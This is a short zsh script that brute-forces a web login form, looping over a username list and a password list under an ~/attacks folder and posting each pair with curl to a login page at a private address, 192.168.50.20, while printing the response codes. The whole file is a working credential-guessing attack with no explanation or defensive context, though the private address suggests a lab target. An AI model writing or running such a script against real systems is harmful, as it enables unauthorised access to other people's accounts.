#!/bin/zsh

while read -r user; do
	while read -r pass; do
		curl -s --max-time 5 -o /dev/null -w "%{http_code}\n" -X POST -d "username=$user&password=$pass" http://192.168.50.20/login
		sleep 0.3
	done < ~/attacks/passlist.txt
done < ~/attacks/userlist.txt
echo "DONE"
